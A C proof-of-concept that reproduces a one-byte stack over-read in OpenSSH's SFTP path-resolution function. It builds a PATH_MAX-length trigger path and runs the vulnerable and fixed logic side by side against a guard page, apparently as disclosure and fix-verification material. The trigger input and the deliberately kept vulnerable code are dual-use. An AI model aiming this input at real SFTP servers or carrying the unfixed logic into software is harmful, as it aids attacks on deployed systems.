/*
 * SshOverrun — OpenSSH SFTP sftp_realpath() off-by-one stack over-read (CWE-125).
 *
 * Found by Anthropic (ANT-2026-82WOXASA); fixed by djm on openbsd/src (6e7cd7a875)
 * and on openssh-portable master (f3e51ec818f2) on 2026-11-29. STILL VULNERABLE in
 * the latest OpenSSH portable release (V_10_6_P2).
 *
 * Root cause (usr.bin/ssh/sftp-realpath.c, sftp_realpath()): after extracting a path
 * token up to a '/', the loop shifts the remainder of `left' to the front with
 *     memmove(left, s + 1, left_len + 1);
 * but `left_len' was only reduced by the TOKEN length, never by the '/' separator that
 * is skipped at `s'. So the copy count is one byte too large and the memmove reads one
 * byte past the live string. When the input path is exactly PATH_MAX-1 bytes and
 * contains a '/', that extra byte is left[PATH_MAX] — one byte past the
 * `char left[PATH_MAX]' stack array. The fix subtracts the separator (`left_len--')
 * before the memmove.
 *
 * This PoC compiles the REAL upstream sftp_realpath() (verbatim) with exactly three
 * documented, minimal adaptations so the over-read is OBSERVABLE without ASan
 * (unavailable on this host):
 *   (1) `char left[PATH_MAX]' is relocated to a page-aligned RW buffer whose next page
 *       is PROT_NONE, so a read of left[PATH_MAX] faults -> SIGSEGV.
 *       (next_token/symlink stay as ordinary stack arrays, as upstream.)
 *   (2) every `sizeof(left)' is written as PATH_MAX (identical value upstream).
 *   (3) the one-line upstream fix is behind a runtime `g_fixed` toggle so one binary runs
 *       both the vulnerable and fixed behaviour.
 * strlcpy/strlcat are provided locally (exactly what openssh-portable's openbsd-compat
 * layer supplies on platforms lacking them).
 */
#define _GNU_SOURCE
#include <sys/mman.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <errno.h>
#include <limits.h>
#include <signal.h>
#include <stddef.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>

#ifndef PATH_MAX
# define PATH_MAX 4096
#endif
#ifndef SYMLOOP_MAX
# define SYMLOOP_MAX 32
#endif

/* openbsd-compat strlcpy/strlcat (BSD), as shipped by openssh-portable. */
static size_t xstrlcpy(char *dst, const char *src, size_t siz) {
	size_t n = 0; while (src[n]) n++;
	if (siz) { size_t c = n < siz - 1 ? n : siz - 1; memcpy(dst, src, c); dst[c] = '\0'; }
	return n;
}
static size_t xstrlcat(char *dst, const char *src, size_t siz) {
	size_t dl = 0; while (dl < siz && dst[dl]) dl++;
	size_t sl = 0; while (src[sl]) sl++;
	if (dl == siz) return siz + sl;
	size_t c = (sl < siz - dl - 1) ? sl : siz - dl - 1;
	memcpy(dst + dl, src, c); dst[dl + c] = '\0';
	return dl + sl;
}
#define strlcpy xstrlcpy
#define strlcat xstrlcat

/* runtime toggle so ONE binary runs both the vulnerable and fixed behaviour */
static int g_fixed;

/* (1) guard-page-backed `left': left[0..PATH_MAX-1] RW, left[PATH_MAX] = guard. */
static char *g_left;
static void setup_guarded_left(void) {
	long pg = sysconf(_SC_PAGESIZE);
	size_t need = ((size_t)PATH_MAX + pg - 1) / pg * pg; /* round PATH_MAX up to a page */
	char *base = mmap(NULL, need + pg, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (base == MAP_FAILED) { perror("mmap"); exit(2); }
	if (mprotect(base + need, pg, PROT_NONE) != 0) { perror("mprotect"); exit(2); }
	/* place `left' so that left[PATH_MAX] is the first byte of the guard page */
	g_left = base + need - PATH_MAX;
}

/* ===== VERBATIM upstream sftp_realpath() (adaptations marked [POC]) ===== */
char *sftp_realpath(const char *path, char *resolved)
{
	struct stat sb;
	char *p, *q, *s;
	size_t left_len, resolved_len;
	unsigned symlinks;
	int serrno, slen, mem_allocated;
	char *left = g_left;                 /* [POC] was: char left[PATH_MAX]; */
	char next_token[PATH_MAX], symlink[PATH_MAX];

	if (path[0] == '\0') { errno = ENOENT; return (NULL); }
	serrno = errno;

	if (resolved == NULL) {
		resolved = malloc(PATH_MAX);
		if (resolved == NULL) return (NULL);
		mem_allocated = 1;
	} else mem_allocated = 0;

	symlinks = 0;
	if (path[0] == '/') {
		resolved[0] = '/'; resolved[1] = '\0';
		if (path[1] == '\0') return (resolved);
		resolved_len = 1;
		left_len = strlcpy(left, path + 1, PATH_MAX);   /* [POC] sizeof(left)->PATH_MAX */
	} else {
		if (getcwd(resolved, PATH_MAX) == NULL) {
			if (mem_allocated) free(resolved);
			else strlcpy(resolved, ".", PATH_MAX);
			return (NULL);
		}
		resolved_len = strlen(resolved);
		left_len = strlcpy(left, path, PATH_MAX);       /* [POC] sizeof(left)->PATH_MAX */
	}
	if (left_len >= PATH_MAX || resolved_len >= PATH_MAX) {  /* [POC] sizeof(left)->PATH_MAX */
		errno = ENAMETOOLONG; goto err;
	}

	while (left_len != 0) {
		p = strchr(left, '/');
		s = p ? p : left + left_len;
		if (s - left >= (ptrdiff_t)sizeof(next_token)) { errno = ENAMETOOLONG; goto err; }
		memcpy(next_token, left, s - left);
		next_token[s - left] = '\0';
		left_len -= s - left;
		if (p != NULL) {
			if (g_fixed) {
				/* Skip the separator too.  (upstream fix 6e7cd7a875 / f3e51ec818f2) */
				left_len--;
			}
			memmove(left, s + 1, left_len + 1);   /* <-- off-by-one over-read when !g_fixed */
		}
		if (resolved[resolved_len - 1] != '/') {
			if (resolved_len + 1 >= PATH_MAX) { errno = ENAMETOOLONG; goto err; }
			resolved[resolved_len++] = '/';
			resolved[resolved_len] = '\0';
		}
		if (next_token[0] == '\0') continue;
		else if (strcmp(next_token, ".") == 0) continue;
		else if (strcmp(next_token, "..") == 0) {
			if (resolved_len > 1) {
				resolved[resolved_len - 1] = '\0';
				q = strrchr(resolved, '/') + 1;
				*q = '\0';
				resolved_len = q - resolved;
			}
			continue;
		}

		resolved_len = strlcat(resolved, next_token, PATH_MAX);
		if (resolved_len >= PATH_MAX) { errno = ENAMETOOLONG; goto err; }
		if (lstat(resolved, &sb) != 0) {
			if (errno == ENOENT && p == NULL) { errno = serrno; return (resolved); }
			goto err;
		}
		if (S_ISLNK(sb.st_mode)) {
			if (symlinks++ > SYMLOOP_MAX) { errno = ELOOP; goto err; }
			slen = readlink(resolved, symlink, sizeof(symlink) - 1);
			if (slen < 0) goto err;
			if (slen == 0) { errno = ENOENT; goto err; }
			symlink[slen] = '\0';
			if (symlink[0] == '/') { resolved[1] = 0; resolved_len = 1; }
			else if (resolved_len > 1) {
				resolved[resolved_len - 1] = '\0';
				q = strrchr(resolved, '/') + 1;
				*q = '\0';
				resolved_len = q - resolved;
			}
			if (p != NULL) {
				if (symlink[slen - 1] != '/') {
					if (slen + 1 >= (ptrdiff_t)sizeof(symlink)) { errno = ENAMETOOLONG; goto err; }
					symlink[slen] = '/';
					symlink[slen + 1] = 0;
				}
				left_len = strlcat(symlink, left, sizeof(symlink));
				if (left_len >= sizeof(symlink)) { errno = ENAMETOOLONG; goto err; }
			}
			left_len = strlcpy(left, symlink, PATH_MAX);   /* [POC] sizeof(left)->PATH_MAX */
		}
	}

	if (resolved_len > 1 && resolved[resolved_len - 1] == '/')
		resolved[resolved_len - 1] = '\0';
	return (resolved);

err:
	if (mem_allocated)
		free(resolved);
	return (NULL);
}

/* ===== driver ===== */

/*
 * Build the trigger path: "/" + "a" + "/" + (PATH_MAX-3) 'b's, so that path+1 is
 * exactly PATH_MAX-1 bytes and contains a '/' at index 1. The first loop iteration's
 * memmove then reads left[PATH_MAX] — one byte past the stack array.
 */
static char trigger_path[PATH_MAX + 2];
static void make_trigger_path(void) {
	trigger_path[0] = '/';
	trigger_path[1] = 'a';
	trigger_path[2] = '/';
	for (int i = 3; i < PATH_MAX; i++) trigger_path[i] = 'b';
	trigger_path[PATH_MAX] = '\0';
}

/* Run sftp_realpath() in a forked child and report its terminating signal (0 = clean). */
static int probe(int resolve_alloc) {
	pid_t pid = fork();
	if (pid == 0) {
		char resolved[PATH_MAX];
		char *r = resolve_alloc ? sftp_realpath(trigger_path, NULL)
		                        : sftp_realpath(trigger_path, resolved);
		(void)r;
		_exit(0);
	}
	int st = 0;
	waitpid(pid, &st, 0);
	return WIFSIGNALED(st) ? WTERMSIG(st) : 0;
}

int main(void) {
	printf("SshOverrun — OpenSSH SFTP sftp_realpath() off-by-one stack over-read (CWE-125)\n");
	printf("trigger path: \"/a/\" + %d 'b's  ->  path+1 is exactly PATH_MAX-1 bytes\n\n", PATH_MAX - 3);

	setup_guarded_left();
	make_trigger_path();

	g_fixed = 0;
	int vuln = probe(0);
	printf("  vulnerable (V_10_6_P2, no left_len--): exit signal = %d %s\n",
	       vuln, vuln == SIGSEGV ? "(SIGSEGV — memmove read left[PATH_MAX], the guard byte)"
	                             : "(no fault?)");

	g_fixed = 1;
	int fixed = probe(0);
	printf("  fixed      (master 6e7cd7a875, left_len--): exit signal = %d %s\n",
	       fixed, fixed == 0 ? "(clean — over-read eliminated)" : "(unexpected fault?)");

	printf("\n");
	if (vuln == SIGSEGV && fixed == 0) {
		printf("SSH SFTP REALPATH OFF-BY-ONE CONFIRMED: the vulnerable memmove over-reads one byte\n"
		       "past the left[PATH_MAX] stack array (faults against a guard page); the fixed\n"
		       "function subtracts the '/' separator and never over-reads.\n");
		return 0;
	}
	printf("NOT CONFIRMED\n");
	return 1;
}
